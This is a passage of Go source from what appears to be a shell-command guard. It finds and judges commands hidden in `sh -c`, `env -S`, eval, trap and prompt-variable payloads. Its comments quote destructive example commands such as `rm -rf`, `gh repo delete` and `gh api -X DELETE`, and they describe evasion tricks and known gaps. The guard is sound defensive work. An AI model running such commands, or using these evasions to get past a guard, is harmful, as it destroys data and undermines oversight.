// testWords are the words a test's comparison can follow (`[ $a = b ]`,
// `test "$a" = b`, `[[ $a = b && $c = d ]]`): a test command, or a word
// joining two of its tests, read past the quotes a
// string that holds the test opens with (`bash -c '[ $a = b ]'`). Arithmetic takes none of them
// before an assignment: `(( 1 && $x = 1 ))` is an error, while `!` and `(`
// are not in the set because `(( ! $x = 1 ))` (bash 3.2) and
// `(( ( $x = 1 ) ))` assign.
var testWords = func() map[string]bool {
	w := map[string]bool{"-a": true, "-o": true, "&&": true, "||": true, `\(`: true}
	for c := range testCommands {
		w[c] = true
	}
	return w
}()

// The operator kinds operatorAt reads.
const (
	opOther  = iota // no assignment: a comparison, a redirection, a pattern
	opAssign        // `=` or a compound assignment
	opStep          // `++` or `--`
)

// operatorAt reads the operator that begins at text[i], and returns its kind
// and its length.
func operatorAt(text string, i int) (kind, n int) {
	c := text[i]
	var next byte
	if i+1 < len(text) {
		next = text[i+1]
	}
	switch c {
	case '=':
		if next == '=' || next == '~' {
			return opOther, 2
		}
		return opAssign, 1
	case '<', '>':
		if next == c {
			if i+2 < len(text) && text[i+2] == '=' {
				return opAssign, 3
			}
			return opOther, 2
		}
		if next == '=' {
			return opOther, 2
		}
	case '+', '-':
		if next == c {
			return opStep, 2
		}
		if next == '=' {
			return opAssign, 2
		}
	case '!':
		if next == '=' {
			return opOther, 2
		}
	default: // * / % & | ^ :
		if next == '=' {
			return opAssign, 2
		}
	}
	return opOther, 1
}

// isBlank reports whether c separates the words of a shell line.
func isBlank(c byte) bool {
	return c == ' ' || c == '\t' || c == '\n'
}

// splitWords is the entries of spelled that splits marks.
func splitWords(spelled map[int][]string, splits map[int]bool) map[int][]string {
	if len(splits) == 0 {
		return nil
	}
	out := make(map[int][]string, len(splits))
	for i := range splits {
		out[i] = spelled[i]
	}
	return out
}

// capIFSSplits reads each word of segs whose fields rest on the default IFS
// (segment.ifsSplit) as a spelling past its bound (spellCapped), which the
// arg_values compare reads as every value (review-guardSet MAJOR-2). It runs
// on a line that names IFS anywhere: which assignment reaches which
// expansion is not modelled, as splitAfterIFS does not model it, so a
// prefix assignment (`IFS=x rm -rf ${U:-x/x}`), which bash does not apply
// to its own command's words, refuses too.
func capIFSSplits(segs []segment) {
	for _, s := range segs {
		for i := range s.ifsSplit {
			s.spelled[i] = []string{spellCapped}
		}
	}
}

// splitAfterIFS reports whether a segment carrying an unquoted fixed output
// shares the command line, at any payload layer, with another segment that
// names IFS (review7-guard finding 2). fixedOutputSegment splits an output on
// the default IFS, and an assignment in a command of its own — `IFS=x;`,
// `export IFS=x`, `read IFS`, one in an outer layer an `eval` runs under —
// changes the split for every expansion after it, a loop's earlier ones too.
// Modelling which assignment reaches which expansion costs more than refusing
// the line, so any other segment that names IFS in any word counts; the
// carrier's own words do not, nor the segment its words make, because a
// prefix assignment (`IFS=x $(…)`) does not reach its own command's
// expansion in bash.
func splitAfterIFS(segs []segment) bool {
	carrying := make([]bool, len(segs))
	carriers := 0
	for i, s := range segs {
		for _, lit := range s.literal {
			if lit.split && !s.fromFixedOutput {
				carrying[i] = true
				carriers++
				break
			}
		}
	}
	if carriers == 0 {
		return false
	}
	// With two carriers or more every segment naming IFS is beside one of
	// them; with one, any naming segment but the carrier itself.
	for i, s := range segs {
		if s.fromFixedOutput || (carriers == 1 && carrying[i]) {
			continue
		}
		if namesIFS(segs[i : i+1]) {
			return true
		}
	}
	return false
}

// ifsSplitSignal is the fail-closed verdict for an unquoted fixed output on a
// command line that names IFS: the words bash splits the output into are not
// the ones the guard read, and they are the command that runs.
func ifsSplitSignal() payloadSignal {
	return payloadSignal{
		id:      ifsSplitEntryID,
		verdict: VerdictBlock,
		family:  familySubstitution,
		reason: "This command line names IFS and runs the words an unquoted substitution's here-document output splits into. " +
			"The guard splits that output on the default IFS only, so the words the shell runs may not be the ones it read.",
		successor: "Quote the substitution, or write the command out in full, " +
			"so the words the shell runs are ones the guard has read.",
	}
}

const (
	kindEnvS = iota + 1
	kindShell
	kindShellWarn
	// kindExecString is a command string carried by a verb that is NOT a shell
	// (`su -c`, `runuser -c`, `script -c`, `flock -c`); kindExecStringWarn is one
	// whose value the guard could not locate.
	kindExecString
	kindExecStringWarn
)

// isShellFamily reports whether cmd is an interpreter whose `-c <string>` runs
// the string as an ordinary shell command line — the same grammar this package's
// tokenizer already parses. Membership decides whether the guard DESCENDS into a
// payload, so a name missing here is a silent allow for every hazard carried
// inside it.
//
// It is one predicate because it was two. The set lived written out at
// classifySegment and at pipesIntoInterpreter, naming only sh/bash/dash(/eval),
// so `zsh -c "gh repo delete owner/repo"` — zsh being the default login shell on
// macOS, one of the two systems this repo's CI runs on — was a confident, silent
// allow for every bundled blocker. Widening one site and not the other is how a
// fix reaches some sites and leaves the rest latent, so there is now nowhere to
// widen but here.
//
// SCOPE: this is the INTERPRETER set, not the wrapper set. A command that merely
// execs another (`nice`, `setsid`, `flock`, `busybox sh`, `su -c`, `script -c`)
// is handled by `wrappers` in match.go, which this does not touch and which has
// its own gaps — see iss-272. Do not read "nowhere left to widen" as covering
// those.
//
// These are true siblings of the original set: each runs its `-c` operand with
// the grammar already parsed, differing only by a name. A different LANGUAGE is
// not a sibling — `python -c` and `perl -e` carry source this tokenizer cannot
// read. Their recorded posture is a loud warn (see 04-surfaces/17-guard.md), but
// that posture is NOT YET IMPLEMENTED: today the payload is one opaque token that
// Tier 2's position-agnostic fail-safe never lands on, so a non-shell interpreter
// carrying a hazard is a SILENT ALLOW. Do not read the comment as describing
// shipped behaviour — it describes the target (iss-315).
//
// `eval` is not a member: it is a builtin, not an interpreter binary, and carries
// its own end-of-options rule, so it keeps its own branch.
func isShellFamily(cmd string) bool {
	// Folded to lower case: on a case-insensitive filesystem `BASH -c` /
	// `RBASH -c` resolve to and run the real interpreter, so a case-varied name
	// must descend into its payload exactly as the lowercase spelling does
	// (gh-315). rbash (restricted bash, a bash symlink on Debian/Ubuntu) and yash
	// (Yet Another Shell) are real POSIX shells whose `-c` runs the same grammar —
	// the unswept siblings of the closed zsh/ksh fix (gh-353).
	return containsString(shellFamily, strings.ToLower(cmd))
}

// shellFamily is the interpreter set isShellFamily tests; one list so the glob
// compare below and the literal one cannot drift apart. `eval` is not a member
// (see isShellFamily) and is tested separately where it matters.
var shellFamily = []string{"sh", "bash", "dash", "zsh", "ksh", "mksh", "ash", "rbash", "yash"}

// shellFamilyGlob resolves a globbed command name to the interpreter (or the
// eval builtin) it can expand to, fail-closed: the first name the pattern
// matches wins, which is enough because every member's payload is read the
// same way. Behind zsh's noglob the caller never asks.
func shellFamilyGlob(pattern string) (string, bool) {
	pattern = strings.ToLower(pattern)
	for _, name := range append(append([]string(nil), shellFamily...), "eval") {
		if globMatches(pattern, name) {
			return name, true
		}
	}
	return "", false
}

// payloadRef is one execute-a-string payload a segment can carry: its family,
// the payload text, and env's trailing operands for an `env -S` value. guessed
// records that the reading rests on GUESSING which program runs — a globbed
// name (`* -c <words>`, `s? -c <words>`) or a name a substitution prints
// (`$(x) -c <words>`). The pattern can expand to `sh`, and it can equally
// expand to a program nothing here names, so the payload is read, but only IN
// ADDITION to Tier 2: the unrecognised-launcher warn is what adr-42 decision 2
// keeps loud when the guard cannot say what runs the rest of the line, and
// letting the guess satisfy speculate's gate dropped it — `* -c gh api -X
// DELETE repos/owner/repo` went from a warn to a silent allow, because `sh -c`
// reads only `gh` as the payload and the operands after it become the
// payload's own positional parameters.
type payloadRef struct {
	kind     int
	family   string
	payload  string
	trailing []string
	guessed  bool
	// shellC marks the string a shell's own `-c` carries, the one place the
	// refusal of a variable-built delete reads (shellcdelete.go).
	shellC bool
}

// payloadRefsOf is payloadsOf, and then payloadsOf again over the segment with
// each double-quoted word whose output is fixed (segment.literal) read as that
// text: `sh -c "$(cat <<'EOF' … EOF)"` hands the shell the document, verbatim
// (review5-guard finding 3). The unknown reading is kept, so every signal it
// raises — the uninspectable payload's warn among them — still stands, and
// the literal reading can only add what the document itself spells. A payload
// both readings return is expanded once. An unquoted fixed output is not one
// word but several, and is read as the segment it makes (fixedOutputSegment).
func payloadRefsOf(s segment) []payloadRef {
	refs := payloadsOf(s)
	if len(s.literal) == 0 {
		return refs
	}
	v := segment{tokens: append([]string(nil), s.tokens...), chain: s.chain,
		globbed: s.globbed, stdinStream: s.stdinStream, read: s.read}
	quoted := false
	for i, lit := range s.literal {
		if i < len(v.tokens) && !lit.split {
			v.tokens[i] = lit.text
			quoted = true
		}
	}
	if !quoted {
		return refs
	}
	type key struct {
		kind    int
		family  string
		payload string
		guessed bool
	}
	seen := map[key]bool{}
	for _, r := range refs {
		seen[key{r.kind, r.family, r.payload, r.guessed}] = true
	}
	for _, r := range payloadsOf(v) {
		if k := (key{r.kind, r.family, r.payload, r.guessed}); !seen[k] {
			seen[k] = true
			refs = append(refs, r)
		}
	}
	return refs
}

// fixedOutputSegment is the command a segment runs once each word holding an
// unquoted fixed output (segment.literal) is replaced by the words bash builds
// from it (joinedLiteral): the output split on blanks and newlines, the
// default IFS, joined to the text beside it, and each word a pattern where it
// holds `*`, `?` or `[`. The words are not read
// again as a command line — bash does not, so a `;` or a `$(` in them is text
// (review6-guard finding 1). A double-quoted fixed output stays one word and
// keeps its record, so the payload readers still reach it. ok is false when the
// segment holds no unquoted fixed output.
func fixedOutputSegment(s segment) (segment, bool) {
	split := false
	for _, lit := range s.literal {
		if lit.split {
			split = true
			break
		}
	}
	if !split {
		return segment{}, false
	}
	out := segment{chain: s.chain, braceGroup: s.braceGroup, stdinStream: s.stdinStream, fromFixedOutput: true, read: s.read}
	var globs []bool
	for i, tok := range s.tokens {
		lit, fixed := s.literal[i]
		if !fixed || !lit.split {
			if fixed {
				if out.literal == nil {
					out.literal = map[int]wordLiteral{}
				}
				out.literal[len(out.tokens)] = lit
			}
			out.tokens = append(out.tokens, tok)
			globs = append(globs, s.globAt(i))
			continue
		}
		for _, w := range lit.words {
			out.tokens = append(out.tokens, w)
			globs = append(globs, strings.ContainsAny(w, "*?["))
		}
	}
	out.globbed = globsOrNil(globs)
	return out, true
}

// carriesReadPayload reports whether the guard READ a payload the segment
// carries on a name it did not have to guess (payloadRef.guessed).
func carriesReadPayload(s segment) bool {
	for _, ref := range payloadsOf(s) {
		if !ref.guessed {
			return true
		}
	}
	return false
}

// singleStringLaunchers run a command handed to them as a single operand by
// passing it to `sh -c`: `watch '<cmd>'`, GNU `parallel '<cmd>' ::: args`. They
// are not shells (isShellFamily misses them) and not wrappers (their operand is a
// shell STRING, not an argv to exec), so a quoted payload was one opaque token
// that defeated even the Tier-2 fail-safe (gh-354). The value maps each launcher
// to its OWN option-argument flags, stepped over so the walk to the command
// operand is not derailed by an interval or a job count.
//
// Like `wrappers`, this is an UPGRADE, not the safety property: a launcher this
// map does not name still takes the Tier-2 posture. It is intentionally small.
var singleStringLaunchers = map[string][]string{
	"watch": {"-n", "--interval"},
	"parallel": {
		"-j", "--jobs", "-N", "-L", "--max-lines", "-n", "--max-args",
		"-I", "-d", "--delimiter", "-C", "--colsep", "--timeout", "--delay",
	},
}

// launcherPayloads returns the command STRINGS a single-string launcher hands
// to `sh -c`: its first non-option operand, but ONLY when that operand is a
// single token carrying a whole command line — the QUOTED form `watch 'git
// push --force'`. The unquoted, multi-token form spreads the command across
// argv, where Tier 2 already restarts at the real command and warns, so it is
// left to that path; classifying it here would switch the Tier-2 fail-safe off
// for the segment and silently allow it. valueFlags are stepped over so an
// interval or a job count is not read as the command operand. Each word is read
// as readWord reads it, every way it can be, from every index in starts (the
// word after each place the launcher can sit) in one walk, and every operand a
// reading reaches is returned.
func launcherPayloads(tokens []string, starts []int, valueFlags []string) []string {
	var out []string
	seen := map[int]bool{}
	stack := append([]int(nil), starts...)
	for len(stack) > 0 {
		i := stack[len(stack)-1]
		stack = stack[:len(stack)-1]
		if i >= len(tokens) || seen[i] {
			continue
		}
		seen[i] = true
		tally(1)
		a := tokens[i]
		if a == "--" {
			if i+1 < len(tokens) {
				if p, ok := packedCommand(tokens[i+1]); ok {
					out = append(out, p)
				}
			}
			continue
		}
		r := readWord(a, valueFlags)
		if a == "-" {
			r = wordReadings{operand: true}
		}
		if r.vanish || r.flag {
			stack = append(stack, i+1)
		}
		if r.takes {
			stack = append(stack, i+2) // its value belongs to the launcher, not to command position
		}
		if r.operand {
			if p, ok := packedCommand(a); ok {
				out = append(out, p)
			}
		}
	}
	return out
}

// packedCommand accepts an operand as a shell payload only when it carries
// whitespace — the mark of a quoted command line packed into one token. Every
// registry hazard needs at least two tokens, so a whitespace-free operand can
// carry none of them, and reading it as a payload would only shadow the Tier-2
// warn the unquoted form already earns.
func packedCommand(op string) (string, bool) {
	if strings.ContainsAny(op, " \t\n\r") {
		return op, true
	}
	return "", false
}

// payloadsOf returns every execute-a-string payload a raw segment can carry,
// reading every place its command can sit (commandArrivals) and every program
// the name there can be (nameCouldBe): a name a substitution prints is any of
// them, so each family's reading is taken.
//
// env -S and the exec-string verbs are read on the raw token chain, at every
// arrival, because env, runuser and flock are also wrappers, and the command
// walk steps through a wrapper to the command it runs — reading the payload
// string as that command. A shell's `-c`, eval, and the single-string launchers
// are read at each command site. Each family reads the words after all the
// places it can sit in ONE walk (the scans take a list of starts), so a line
// whose command an unknown word puts in several places costs what one does.
//
// A globbed interpreter name (`s? -c '<hazard>'`) is read as the pattern it
// is, for the same reason matchSegment reads a globbed command name: bash
// expands it before exec, and a payload behind a name this lookup does not
// open is one opaque token nothing else reaches — a SILENT allow, unlike a
// globbed wrapper name, which Tier 2 still warns on. That reading, like one
// on a name a substitution prints, is a guess (payloadRef.guessed).
func payloadsOf(s segment) []payloadRef {
	var out []payloadRef
	add := func(kind int, family, payload string, trailing []string, guessed bool) {
		out = append(out, payloadRef{kind: kind, family: family, payload: payload, trailing: trailing, guessed: guessed})
	}
	arrivals := arrivalsOf(s)
	// starts returns the word after every arrival (or command site) whose name
	// can be one of names, split by whether the name was guessed.
	starts := func(at []arrival, names ...string) (known, guessed []int) {
		for _, a := range at {
			tok := s.tokens[a.idx]
			if !nameCouldBeAny(tok, names) {
				continue
			}
			// A script's table may say which program the word is.
			some, none := false, false
			if isUnknown(tok) && s.names != nil {
				some, none = s.namesOneOf(a.idx, names)
			}
			switch {
			case none:
			case some || !isUnknown(tok):
				known = append(known, a.idx+1)
			default:
				guessed = append(guessed, a.idx+1)
			}
		}
		return known, guessed
	}

	envKnown, envGuessed := starts(arrivals, "env")
	for _, v := range scanEnvSplits(s.tokens, envKnown) {
		add(kindEnvS, familyEnvS, v.value, v.trailing, false)
	}
	for _, v := range scanEnvSplits(s.tokens, envGuessed) {
		add(kindEnvS, familyEnvS, v.value, v.trailing, true)
	}
	out = append(out, execStringPayloads(s.tokens, arrivals)...)
	// A package runner's shell string (`npx -c '<script>'`, `pnpm exec -c
	// '<script>'`) is read as a shell's `-c` string is.
	for _, p := range runnerShellPayloads(s.tokens, arrivals) {
		add(kindShell, familyShell, p, nil, false)
	}
	for _, p := range promptPayloads(s.tokens) {
		add(kindShell, familyShell, p, nil, false)
	}
	// A zsh glob qualifier that runs code runs it as eval runs a string
	// (segment.qualifierCode).
	for _, p := range s.qualifierCode {
		add(kindShell, familyShell, p, nil, false)
	}
	for _, w := range []string{"env", "sudo"} {
		known, guessed := starts(arrivals, w)
		for _, group := range []struct {
			at      []int
			guessed bool
		}{{known, false}, {guessed, true}} {
			for _, i := range group.at {
				for _, body := range exportedFunctionBodies(s.tokens[i:], w) {
					add(kindShell, familyShell, body, nil, group.guessed)
				}
			}
		}
	}

	sites := commandSites(s)
	// A shell's `-c`: literal names, globbed names that can expand to one, and
	// names a substitution prints.
	var shellKnown, shellGuessed []int
	var evalKnown []int
	firstUnknown := -1
	for _, a := range sites {
		tok := s.tokens[a.idx]
		cmd := path.Base(tok)
		switch {
		case isUnknown(tok):
			if firstUnknown < 0 {
				firstUnknown = a.idx
			}
			shellGuessed = append(shellGuessed, a.idx)
		case nameCouldBeAny(tok, shellFamily):
			shellKnown = append(shellKnown, a.idx)
		case cmd == "eval":
			evalKnown = append(evalKnown, a.idx)
		case stringRunners[cmd] != nil:
			for _, p := range stringRunners[cmd](s.tokens[a.idx+1:]) {
				add(kindShell, familyShell, p, nil, false)
			}
		case !a.noglob && s.globAt(a.idx):
			if name, ok := shellFamilyGlob(cmd); ok {
				if name == "eval" {
					if p, ok := evalPayload(s.tokens[a.idx+1:]); ok {
						add(kindShell, familyShell, p, nil, true)
					}
				} else {
					shellGuessed = append(shellGuessed, a.idx)
				}
			}
		}
	}
	for _, i := range evalKnown {
		if p, ok := evalPayload(s.tokens[i+1:]); ok {
			add(kindShell, familyShell, p, nil, false)
		}
	}
	// A name a substitution prints can be eval. Its payload is read at the
	// first such place only: every later one's words are in it, where the walk
	// inside the payload reaches them the same way.
	if firstUnknown >= 0 {
		if p, ok := guessedEvalPayload(s.tokens[firstUnknown+1:]); ok {
			add(kindShell, familyShell, p, nil, true)
		}
	}
	for _, group := range []struct {
		sites   []int
		guessed bool
	}{{shellKnown, false}, {shellGuessed, true}} {
		if len(group.sites) == 0 {
			continue
		}
		values, unresolved := shellCPayloads(s.tokens, group.sites)
		for _, p := range values {
			out = append(out, payloadRef{kind: kindShell, family: familyShell, payload: p, guessed: group.guessed, shellC: true})
		}
		if unresolved {
			// A `-c` string is present but its operand could not be located;
			// fail safe to a loud WARN, never a silent allow.
			add(kindShellWarn, familyShell, "", nil, group.guessed)
		}
	}
	// watch/parallel hand a single quoted operand to `sh -c`, so the packed
	// command string is inspected exactly as a shell payload is (gh-354). The
	// lookup is folded for the same reason isShellFamily is: `WATCH` runs on a
	// case-insensitive filesystem (gh-315).
	for _, name := range []string{"parallel", "watch"} {
		known, guessed := starts(sites, name)
		for _, p := range launcherPayloads(s.tokens, known, singleStringLaunchers[name]) {
			add(kindShell, familyShell, p, nil, false)
		}
		for _, p := range launcherPayloads(s.tokens, guessed, singleStringLaunchers[name]) {
			add(kindShell, familyShell, p, nil, true)
		}
	}
	return out
}

// splitStringValue returns the first `env -S` value a raw segment carries and
// env's trailing operands (payloadsOf reads them all).
func splitStringValue(tokens []string) (string, []string, bool) {
	var starts []int
	for _, a := range commandArrivals(tokens) {
		if nameCouldBe(tokens[a.idx], "env") {
			starts = append(starts, a.idx+1)
		}
	}
	if vs := scanEnvSplits(tokens, starts); len(vs) > 0 {
		return vs[0].value, vs[0].trailing, true
	}
	return "", nil, false
}

// envSplit is one `env -S` value and env's operands after it, which env
// appends to the split argv.
type envSplit struct {
	value    string
	trailing []string
}

// scanEnvSplits scans the option tokens of every env the walk can arrive at
// (from each index in starts, in one walk) for a split-string flag in any of its spellings: separate `-S <v>`, glued `-S<v>`,
// the `--split-string=<v>` and `--s`...`--split-string` prefix range, and a
// short cluster carrying S (`-iS<v>`, `-iS <v>`). It returns every RAW value a
// reading finds with env's trailing operands after it — or none when this env
// carries no split-string flag. The scan stops at command position so it never
// reads the launched command's own arguments. Every env in the chain is read
// (commandArrivals steps an env carrying no split-string flag as an ordinary
// wrapper), so `env -i env -S <v>` reaches the inner env.
//
// A word is read as unknown.go reads it: an unknown dash-word may be the
// split-string flag with its value glued on, a value the guard cannot see and
// envInspect refuses, and otherwise may be any other option, value-taking or
// not.
func scanEnvSplits(tokens []string, starts []int) []envSplit {
	var out []envSplit
	found := func(value string, end int) {
		if end > len(tokens) {
			end = len(tokens)
		}
		out = append(out, envSplit{value: value, trailing: tokens[end:]})
	}
	seen := map[int]bool{}
	stack := append([]int(nil), starts...)
	for len(stack) > 0 {
		i := stack[len(stack)-1]
		stack = stack[:len(stack)-1]
		if i >= len(tokens) || seen[i] {
			continue
		}
		seen[i] = true
		tally(1)
		tok := tokens[i]
		if tok == "--" || tok == "-" {
			continue // command/operand position: no split flag here
		}
		if isUnknown(tok) {
			// A word that can be the split-string flag can carry its value
			// glued on, where the guard cannot read it: that value is not a
			// plain command, which refuses the segment (envInspect), so it is
			// the one reading returned, and the scan need look no further.
			if flagCouldBe(tok, "--split-string") || unknownFlagCouldBe(tok, "--s") || clusterCouldCarry(tok, 'S') {
				found(tok, i+1)
				return out
			}
			r := readWord(tok, envValueFlags)
			if r.vanish || r.flag {
				stack = append(stack, i+1)
			}
			if r.takes {
				stack = append(stack, i+2)
			}
			continue
		}
		if !strings.HasPrefix(tok, "-") {
			continue // command/operand position: no split flag here
		}
		if strings.HasPrefix(tok, "--") {
			name, val, hasEq := splitLongOpt(tok)
			if isSplitStringLong(name) {
				switch {
				case hasEq:
					found(val, i+1)
				case i+1 < len(tokens):
					found(tokens[i+1], i+2)
				default:
					found("", i+1)
				}
				continue
			}
			if !hasEq && longEnvTakesValue(name) {
				stack = append(stack, i+2) // its value is the next token, not command position
			} else {
				stack = append(stack, i+1)
			}
			continue
		}
		val, gluedVal, isSplit, takesNext := shortClusterSplit(tok)
		if isSplit {
			switch {
			case gluedVal:
				found(val, i+1)
			case i+1 < len(tokens):
				found(tokens[i+1], i+2)
			default:
				found("", i+1)
			}
			continue
		}
		if takesNext {
			stack = append(stack, i+2) // a value-taking short flag other than S ended the cluster
		} else {
			stack = append(stack, i+1)
		}
	}
	return out
}

// envValueFlags are env's own options that take the next word as their value.
var envValueFlags = []string{"-u", "-C", "-a", "--unset", "--chdir", "--argv0", "-S", "--split-string"}

// splitLongOpt splits `--name=value` into its parts; without an `=` the whole
// token is the name.
func splitLongOpt(tok string) (name, val string, hasEq bool) {
	if eq := strings.IndexByte(tok, '='); eq >= 0 {
		return tok[:eq], tok[eq+1:], true
	}
	return tok, "", false
}

// isSplitStringLong reports whether a long-option name is an unambiguous
// abbreviation of --split-string. getopt_long accepts any non-ambiguous prefix,
// and --split-string is env's only long option beginning with "s", so every
// prefix from --s down to the full spelling means split-string.
func isSplitStringLong(name string) bool {
	return len(name) >= 3 && strings.HasPrefix("--split-string", name)
}

// longEnvTakesValue reports whether one of env's long options consumes the
// FOLLOWING token as its value (`env --chdir /x -S <v>`), so the scan steps over
// the value rather than reading it as command position and missing a later -S.
func longEnvTakesValue(name string) bool {
	switch name {
	case "--unset", "--chdir", "--argv0":
		return true
	}
	return false
}

// shortClusterSplit inspects a short-option cluster (`-i`, `-iS`, `-iSval`, `-u`)
// for env's split-string flag S. isSplit reports S is present; gluedVal reports
// its value was attached in the same token, in which case val holds it; when S is
// present but not glued the value is the next token. takesNext reports that,
// absent S, the cluster ended on a different value-taking short flag whose value
// is the next token, so the caller steps over it.
func shortClusterSplit(tok string) (val string, gluedVal, isSplit, takesNext bool) {
	for j := 1; j < len(tok); j++ {
		c := tok[j]
		if c == 'S' {
			rest := tok[j+1:]
			return rest, rest != "", true, false
		}
		// env's other value-taking short flags: -u NAME, -C DIR, -a ARG. A glued
		// value consumes the rest of the cluster; otherwise the next token is the
		// value. Either way the cluster ends and there is no S beyond it.
		if c == 'u' || c == 'C' || c == 'a' {
			if j+1 < len(tok) {
				return "", false, false, false
			}
			return "", false, false, true
		}
		// A boolean short flag (-i, -0, -v, -P): keep scanning the cluster.
	}
	return "", false, false, false
}

// envInspect decodes an env -S value against env's fixed escape table and, when
// the decoded value passes the plain-command whitelist, splits it on whitespace
// and appends env's trailing operands. The second return is false — meaning env
// uninspectable, which the caller turns into a fail-closed BLOCK — whenever the
// value is not provably plain. Over-blocking is the fail-safe direction; a
// guess-and-allow (an earlier attempt) or a guess-and-warn is not.
func envInspect(value string, trailing []string) ([]string, bool) {
	decoded, ok := decodeEnvS(value)
	if !ok || !isPlainCommand(decoded) {
		return nil, false
	}
	return append(strings.Fields(decoded), trailing...), true
}

// decodeEnvS decodes GNU env's finite -S escape table. ok is false on any escape
// outside the table (a residual backslash env itself would reject), so an
// unknown escape fails closed rather than being left literal.
func decodeEnvS(raw string) (string, bool) {
	if !strings.ContainsRune(raw, '\\') {
		return raw, true
	}
	var b strings.Builder
	for i := 0; i < len(raw); i++ {
		c := raw[i]
		if c != '\\' {
			b.WriteByte(c)
			continue
		}
		if i+1 >= len(raw) {
			return "", false // trailing backslash
		}
		i++
		switch raw[i] {
		case '_':
			b.WriteByte(' ')
		case 't':
			b.WriteByte('\t')
		case 'n':
			b.WriteByte('\n')
		case 'r':
			b.WriteByte('\r')
		case 'f':
			b.WriteByte('\f')
		case 'v':
			b.WriteByte('\v')
		case '#':
			b.WriteByte('#')
		case '\\':
			b.WriteByte('\\')
		case '$':
			b.WriteByte('$')
		default:
			return "", false // an escape env would reject; fail closed
		}
	}
	return b.String(), true
}

// isPlainCommand is the env-special WHITELIST gate: split-and-match runs ONLY
// when the escape-decoded value is provably a plain command line. Anything else —
// a residual backslash, a `$` expansion (whether decoded from `\$` or a bare
// `$VAR`), a quote env would remove, a leading `-` env would re-parse as an
// option, or a `#` comment — fails the gate and the caller blocks. This is a
// whitelist, not a denylist: a novel env-special form cannot slip through by not
// being on a list of known-special constructs.
func isPlainCommand(s string) bool {
	trimmed := strings.TrimLeft(s, " \t\n\r\f\v")
	if trimmed == "" || trimmed[0] == '-' {
		return false
	}
	for i := 0; i < len(s); i++ {
		switch s[i] {
		case '\\', '$', '\'', '"', '#', unknownMark, varMark:
			return false
		}
	}
	return true
}

// evalPayload returns the arguments eval joins and runs. A single leading `--`
// (end-of-options) is dropped before the operands are joined; `eval --
// '<payload>'` tokenized to command `--` and allowed.
func evalPayload(args []string) (string, bool) {
	if len(args) > 0 && args[0] == "--" {
		args = args[1:]
	}
	if len(args) == 0 {
		return "", false
	}
	return strings.Join(args, " "), true
}

// promptVars are the prompt strings bash decodes and then expands, command
// substitutions included: PS4 before each traced command, PS0/PS1/PS2 at an
// interactive prompt.
var promptVars = map[string]bool{"PS0": true, "PS1": true, "PS2": true, "PS4": true}

// promptPayloads returns the text a line hands bash to run through a prompt
// variable (iss-2610090925390900): the decoded value of every PS0/PS1/PS2/PS4
// assignment, whose substitutions the judge then reads, and the value of every
// PROMPT_COMMAND assignment, which bash runs as a command line. Any known word
// spelling the assignment counts, so a prefix, an env operand and a
// declaration builtin's argument (`export PS4=…`) are all read; whether
// tracing or an interactive shell then reaches the value is not decided here,
// because `bash -x`, SHELLOPTS, BASHOPTS and `-i` each do.
func promptPayloads(tokens []string) []string {
	var out []string
	for _, t := range tokens {
		if isUnknown(t) {
			continue
		}
		eq := strings.IndexByte(t, '=')
		if eq <= 0 {
			continue
		}
		name, value := t[:eq], t[eq+1:]
		// PS4+='…' appends to the prompt, and the text it adds runs as
		// PS4='…' would (iss-2610121214249290).
		if n, e, _, _, ok := splitAssignment(t); ok {
			name, value = n, t[e+1:]
		}
		switch {
		case promptVars[name]:
			// The expanded prompt is printed, not run, so the value is judged
			// as echo's argument: its substitutions run, their output does not.
			if v := decodePromptOctal(value); strings.Contains(v, "$(") || strings.Contains(v, "`") {
				out = append(out, "echo "+v)
			}
		case name == "PROMPT_COMMAND" && strings.TrimSpace(value) != "":
			out = append(out, value)
		}
	}
	return out
}

// decodePromptOctal decodes the `\nnn` octal escapes bash decodes in a prompt
// string before expanding it, so `\044(…)` is read as the `$(…)` it becomes.
func decodePromptOctal(s string) string {
	if !strings.Contains(s, `\`) {
		return s
	}
	var b strings.Builder
	for i := 0; i < len(s); i++ {
		if s[i] == '\\' && isOctal3(s[i+1:]) {
			b.WriteByte((s[i+1]-'0')<<6 | (s[i+2]-'0')<<3 | (s[i+3] - '0'))
			i += 3
			continue
		}
		b.WriteByte(s[i])
	}
	return b.String()
}

// isOctal3 reports whether s starts with three octal digits.
func isOctal3(s string) bool {
	if len(s) < 3 {
		return false
	}
	for i := 0; i < 3; i++ {
		if s[i] < '0' || s[i] > '7' {
			return false
		}
	}
	return true
}

// exportedFunctionBodies returns the body of every exported function an env
// or sudo (w) puts in the command's environment: an operand before the command
// named BASH_FUNC_<name>%% whose value starts `()`, which bash imports as a
// function at startup, so a command named <name> runs the body
// (iss-2610090925399967). The scan steps w's own options, with the value a
// value flag takes (wrapperValueFlags), and the `=` operands envAssigns admits;
// it stops at the first other word, which is the command.
func exportedFunctionBodies(args []string, w string) []string {
	var out []string
	for i := 0; i < len(args); i++ {
		a := args[i]
		switch {
		case a == "--":
			continue
		case strings.HasPrefix(a, "-"):
			for _, f := range wrapperValueFlags[w] {
				if a == f {
					i++
					break
				}
			}
			continue
		case !isWrapperAssignment(a):
			return out
		}
		eq := strings.IndexByte(a, '=')
		name, value := a[:eq], strings.TrimLeft(a[eq+1:], " \t\n")
		if strings.HasPrefix(name, "BASH_FUNC_") && strings.HasSuffix(name, "%%") && strings.HasPrefix(value, "()") {
			out = append(out, value[2:])
		}
	}
	return out
}

// stringRunners maps each builtin named here, which runs a string from its
// arguments in the running shell, to how those strings are found. eval's is
// read apart (evalPayload).
var stringRunners = map[string]func(args []string) []string{
	"eval":      nil,
	"mapfile":   mapfileCallbacks,
	"readarray": mapfileCallbacks,
	"trap": func(args []string) []string {
		if p, ok := trapAction(args); ok {
			return []string{p}
		}
		return nil
	},
}

// trapAction returns the command line `trap ACTION SIGNAL…` stores, which the
// shell runs when a listed signal arrives, EXIT included
// (iss-2610090821476887). The forms that carry no command return false:
// `-p`/`-l` list, `-` resets, a single operand resets that signal, and a first
// operand that is a signal number makes every operand a signal to reset
// (POSIX). An empty ACTION ignores the signal and runs nothing.
func trapAction(args []string) (string, bool) {
	if len(args) > 0 && (args[0] == "-p" || args[0] == "-l") {
		return "", false
	}
	if len(args) > 0 && args[0] == "--" {
		args = args[1:]
	}
	if len(args) < 2 || args[0] == "-" || args[0] == "" || allDigits(args[0]) {
		return "", false
	}
	return args[0], true
}

// mapfileCallbacks returns the CALLBACK of `mapfile -C CALLBACK` (or
// `readarray`), which bash evaluates as a command line every quantum of lines
// read. The option is read separate (`-C cb`) or glued (`-Ccb`); the scan
// stops at `--` or the first operand. An unknown dash-word that can carry C
